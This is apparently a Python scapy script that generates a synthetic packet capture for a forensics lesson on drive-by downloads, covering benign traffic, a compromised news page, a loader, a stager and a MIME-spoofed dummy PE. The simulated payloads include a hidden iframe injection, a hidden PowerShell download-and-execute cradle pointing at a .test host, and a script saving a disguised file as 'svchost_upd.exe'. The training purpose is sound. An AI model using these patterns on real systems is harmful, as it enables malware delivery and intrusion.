#!/usr/bin/env python3
"""Generate 100% synthetic RFC 1918 / RFC 5737 Drive-By Download & Staged Payload PCAP for Lesson 18."""
import os, struct, zlib
from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, wrpcap

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lesson18_driveby_payloads.pcap")
os.makedirs(os.path.dirname(OUT), exist_ok=True)

VICTIM_IP = "192.168.80.104"
VICTIM_MAC = "00:50:56:a1:18:04"
BENIGN_IP = "192.168.80.112"
BENIGN_MAC = "00:50:56:a1:18:12"
DNS_IP = "192.168.80.53"
DNS_MAC = "00:50:56:a1:18:53"
GW_MAC = "00:50:56:a1:18:01"

NEWS_IP = "203.0.113.40"     # daily-tech-brief.test
CDN_IP = "203.0.113.55"      # cdn-assets-sync.test
MEDIA_IP = "203.0.113.88"    # media-cache-node.test
PORTAL_IP = "203.0.113.20"   # intranet-portal.test (benign noise)

CHROME_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
PS_UA = "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.4046"

pkts = []
t = 1766224800.0  # 2026-12-20 10:00:00 UTC

def add_pkt(p, dt=0.012):
    global t
    t += dt
    p.time = t
    pkts.append(p)

def add_dns(src_ip, src_mac, sport, txid, qname, ans_ip):
    q = Ether(src=src_mac, dst=DNS_MAC) / IP(src=src_ip, dst=DNS_IP) / UDP(sport=sport, dport=53) / DNS(id=txid, rd=1, qd=DNSQR(qname=qname))
    add_pkt(q, 0.04)
    r = Ether(src=DNS_MAC, dst=src_mac) / IP(src=DNS_IP, dst=src_ip) / UDP(sport=53, dport=sport) / DNS(
        id=txid, qr=1, aa=0, rd=1, ra=1, qd=DNSQR(qname=qname), an=DNSRR(rrname=qname, rdata=ans_ip, ttl=300)
    )
    add_pkt(r, 0.018)

def add_http_tx(src_ip, src_mac, dst_ip, sport, dport, req_bytes, resp_bytes, gap=0.05):
    c_seq = 10000
    s_seq = 50000
    # 3-way handshake
    add_pkt(Ether(src=src_mac, dst=GW_MAC)/IP(src=src_ip, dst=dst_ip)/TCP(sport=sport, dport=dport, flags="S", seq=c_seq), gap)
    c_seq += 1
    add_pkt(Ether(src=GW_MAC, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dport, dport=sport, flags="SA", seq=s_seq, ack=c_seq), 0.015)
    s_seq += 1
    add_pkt(Ether(src=src_mac, dst=GW_MAC)/IP(src=src_ip, dst=dst_ip)/TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), 0.008)

    # Send request
    add_pkt(Ether(src=src_mac, dst=GW_MAC)/IP(src=src_ip, dst=dst_ip)/TCP(sport=sport, dport=dport, flags="PA", seq=c_seq, ack=s_seq)/Raw(req_bytes), 0.010)
    c_seq += len(req_bytes)
    add_pkt(Ether(src=GW_MAC, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dport, dport=sport, flags="A", seq=s_seq, ack=c_seq), 0.012)

    # Send response in 1380-byte MSS chunks
    mss = 1380
    for i in range(0, len(resp_bytes), mss):
        chunk = resp_bytes[i:i+mss]
        flags = "PA" if i + mss >= len(resp_bytes) else "A"
        add_pkt(Ether(src=GW_MAC, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dport, dport=sport, flags=flags, seq=s_seq, ack=c_seq)/Raw(chunk), 0.008)
        s_seq += len(chunk)
        add_pkt(Ether(src=src_mac, dst=GW_MAC)/IP(src=src_ip, dst=dst_ip)/TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), 0.006)

    # Clean FIN teardown
    add_pkt(Ether(src=src_mac, dst=GW_MAC)/IP(src=src_ip, dst=dst_ip)/TCP(sport=sport, dport=dport, flags="FA", seq=c_seq, ack=s_seq), 0.015)
    c_seq += 1
    add_pkt(Ether(src=GW_MAC, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dport, dport=sport, flags="FA", seq=s_seq, ack=c_seq), 0.012)
    s_seq += 1
    add_pkt(Ether(src=src_mac, dst=GW_MAC)/IP(src=src_ip, dst=dst_ip)/TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), 0.008)

def make_real_png():
    """Build a 100% valid 8x8 RGBA PNG with real 89 50 4E 47 magic bytes."""
    def chunk(ctype, data):
        c = ctype + data
        return struct.pack(">I", len(data)) + c + struct.pack(">I", zlib.crc32(c) & 0xffffffff)
    ihdr = struct.pack(">IIBBBBB", 8, 8, 8, 6, 0, 0, 0)
    raw_rows = b"".join(b"\x00" + (b"\x22\xd3\xee\xff" * 8) for _ in range(8))
    idat = zlib.compress(raw_rows)
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", idat) + chunk(b"IEND", b"")

def make_synthetic_pe_artifact():
    """Build a 100% harmless non-executable 2048-byte dummy file with MZ/PE magic header for MIME-spoofing forensics."""
    buf = bytearray(2048)
    # DOS Header (MZ + e_lfanew = 0x80)
    buf[0:2] = b"MZ"
    buf[2:4] = b"\x90\x00"
    buf[4:6] = b"\x03\x00"
    buf[0x3c:0x40] = struct.pack("<I", 0x80)
    stub = b"This program cannot be run in DOS mode.\r\n$"
    buf[0x4e:0x4e+len(stub)] = stub
    # PE Signature + minimal COFF header at 0x80 so 'file' recognizes PE32 executable
    buf[0x80:0x84] = b"PE\x00\x00"
    buf[0x84:0x86] = struct.pack("<H", 0x014c)  # IMAGE_FILE_MACHINE_I386
    buf[0x86:0x88] = struct.pack("<H", 1)       # NumberOfSections
    buf[0x94:0x96] = struct.pack("<H", 0xe0)    # SizeOfOptionalHeader
    buf[0x96:0x98] = struct.pack("<H", 0x0102)  # Characteristics: EXECUTABLE_IMAGE | 32BIT_MACHINE
    # Optional header magic (PE32 = 0x010b) + subsystem (GUI = 2)
    buf[0x98:0x9a] = struct.pack("<H", 0x010b)
    buf[0xdc:0xde] = struct.pack("<H", 2)
    # Fill remainder with clear benign lab marker
    marker = b"ECACADEMY-SYNTHETIC-PE-LAB-ARTIFACT-NON-EXECUTABLE-FOR-WIRESHARK-FORENSICS\n"
    pos = 0x180
    while pos < len(buf):
        take = min(len(marker), len(buf) - pos)
        buf[pos:pos+take] = marker[:take]
        pos += take
    return bytes(buf)

# 0) Benign background traffic from 192.168.80.112 -> intranet-portal.test
add_dns(BENIGN_IP, BENIGN_MAC, 51001, 0x1801, "intranet-portal.test", PORTAL_IP)
portal_body = b"<html><head><title>Corporate Intranet</title></head><body><h1>Weekly Announcements</h1><p>Quarterly patching window is Sunday at 02:00 UTC.</p></body></html>"
add_http_tx(
    BENIGN_IP, BENIGN_MAC, PORTAL_IP, 52100, 80,
    f"GET /dashboard.html HTTP/1.1\r\nHost: intranet-portal.test\r\nUser-Agent: {CHROME_UA}\r\nAccept: text/html\r\nConnection: close\r\n\r\n".encode(),
    f"HTTP/1.1 200 OK\r\nServer: nginx/1.24.0\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {len(portal_body)}\r\nConnection: close\r\n\r\n".encode() + portal_body,
    gap=0.25
)

# 1) Stage 1: Victim browses compromised news site daily-tech-brief.test
add_dns(VICTIM_IP, VICTIM_MAC, 53110, 0x1810, "daily-tech-brief.test", NEWS_IP)
article_html = (
    b"<!DOCTYPE html><html><head><title>Enterprise Cloud Trends 2026</title></head><body>"
    b"<h1>Enterprise Cloud Adoption Trends 2026</h1>"
    b"<p>Organizations continue migrating hybrid workloads into automated telemetry pipelines.</p>"
    b"<img src=\"/static/site_icon.png\" alt=\"Daily Tech Brief\">"
    b"<!-- Injected drive-by loader tag -->"
    b"<iframe src=\"http://cdn-assets-sync.test/js/loader.js\" width=\"0\" height=\"0\" style=\"display:none\"></iframe>"
    b"<script src=\"http://cdn-assets-sync.test/js/loader.js\"></script>"
    b"</body></html>"
)
add_http_tx(
    VICTIM_IP, VICTIM_MAC, NEWS_IP, 54010, 80,
    f"GET /articles/cloud-trends.html HTTP/1.1\r\nHost: daily-tech-brief.test\r\nUser-Agent: {CHROME_UA}\r\nAccept: text/html,application/xhtml+xml\r\nConnection: close\r\n\r\n".encode(),
    f"HTTP/1.1 200 OK\r\nServer: Apache/2.4.58\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {len(article_html)}\r\nConnection: close\r\n\r\n".encode() + article_html,
    gap=0.45
)

# 1b) Victim fetches genuine PNG site icon from daily-tech-brief.test
real_png = make_real_png()
add_http_tx(
    VICTIM_IP, VICTIM_MAC, NEWS_IP, 54011, 80,
    f"GET /static/site_icon.png HTTP/1.1\r\nHost: daily-tech-brief.test\r\nUser-Agent: {CHROME_UA}\r\nReferer: http://daily-tech-brief.test/articles/cloud-trends.html\r\nAccept: image/png\r\nConnection: close\r\n\r\n".encode(),
    f"HTTP/1.1 200 OK\r\nServer: Apache/2.4.58\r\nContent-Type: image/png\r\nContent-Length: {len(real_png)}\r\nConnection: close\r\n\r\n".encode() + real_png,
    gap=0.18
)

# 2) Stage 2a: Browser automatically loads injected loader.js from cdn-assets-sync.test with Referer pointing back to news article
add_dns(VICTIM_IP, VICTIM_MAC, 53111, 0x1811, "cdn-assets-sync.test", CDN_IP)
loader_js = (
    b"// ECACADEMY-SYNTHETIC-LAB-LOADER (100% benign simulation)\n"
    b"const stage2Url = 'http://cdn-assets-sync.test/updates/stage2_dropper.ps1';\n"
    b"const cmd = 'powershell.exe -NoP -W Hidden -Exec Bypass -Command IEX (New-Object Net.WebClient).DownloadString(\"' + stage2Url + '\")';\n"
    b"console.log('Simulated drive-by trigger ->', cmd);\n"
)
add_http_tx(
    VICTIM_IP, VICTIM_MAC, CDN_IP, 54012, 80,
    f"GET /js/loader.js HTTP/1.1\r\nHost: cdn-assets-sync.test\r\nUser-Agent: {CHROME_UA}\r\nReferer: http://daily-tech-brief.test/articles/cloud-trends.html\r\nAccept: */*\r\nConnection: close\r\n\r\n".encode(),
    f"HTTP/1.1 200 OK\r\nServer: nginx/1.22.1\r\nContent-Type: application/javascript\r\nContent-Length: {len(loader_js)}\r\nConnection: close\r\n\r\n".encode() + loader_js,
    gap=0.22
)

# 2b) Stage 2b: User-Agent PIVOT! WindowsPowerShell fetches stage2_dropper.ps1 (no Referer!)
ps_stager = (
    b"# ECACADEMY-SYNTHETIC-LAB-STAGER (100% benign simulation)\n"
    b"$PayloadUrl = 'http://media-cache-node.test/img/banner_logo.png'\n"
    b"$OutFile    = Join-Path $env:TEMP 'svchost_upd.exe'\n"
    b"Invoke-WebRequest -Uri $PayloadUrl -OutFile $OutFile\n"
    b"Write-Output '[LAB] Downloaded disguised stage-3 payload to' $OutFile\n"
)
add_http_tx(
    VICTIM_IP, VICTIM_MAC, CDN_IP, 54018, 80,
    f"GET /updates/stage2_dropper.ps1 HTTP/1.1\r\nHost: cdn-assets-sync.test\r\nUser-Agent: {PS_UA}\r\nAccept: */*\r\nConnection: close\r\n\r\n".encode(),
    f"HTTP/1.1 200 OK\r\nServer: nginx/1.22.1\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Length: {len(ps_stager)}\r\nConnection: close\r\n\r\n".encode() + ps_stager,
    gap=1.80
)

# 3) Stage 3: PowerShell fetches disguised PE payload banner_logo.png from media-cache-node.test (MIME-type spoofing!)
add_dns(VICTIM_IP, VICTIM_MAC, 53112, 0x1812, "media-cache-node.test", MEDIA_IP)
fake_png_pe = make_synthetic_pe_artifact()
add_http_tx(
    VICTIM_IP, VICTIM_MAC, MEDIA_IP, 54025, 80,
    f"GET /img/banner_logo.png HTTP/1.1\r\nHost: media-cache-node.test\r\nUser-Agent: {PS_UA}\r\nAccept: */*\r\nConnection: close\r\n\r\n".encode(),
    f"HTTP/1.1 200 OK\r\nServer: Apache/2.4.52\r\nContent-Type: image/png\r\nContent-Disposition: inline; filename=\"banner_logo.png\"\r\nContent-Length: {len(fake_png_pe)}\r\nConnection: close\r\n\r\n".encode() + fake_png_pe,
    gap=1.15
)

wrpcap(OUT, pkts)
print(f"Wrote {len(pkts)} packets to {OUT}")
